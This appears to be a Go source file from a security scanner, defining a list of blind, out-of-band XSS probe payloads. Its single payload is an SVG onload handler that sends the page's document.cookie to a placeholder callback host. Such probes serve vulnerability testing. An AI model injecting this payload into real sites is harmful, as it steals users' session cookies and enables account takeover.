package probes

// Blind / out-of-band XSS payloads.
type Payload struct { Value string }
var probes = []Payload{
    {Value: "<svg/onload=fetch('//{OAST_HOST}/svg?'+document.cookie)>"},
}
func GetBlindPayloads() []Payload { return probes }
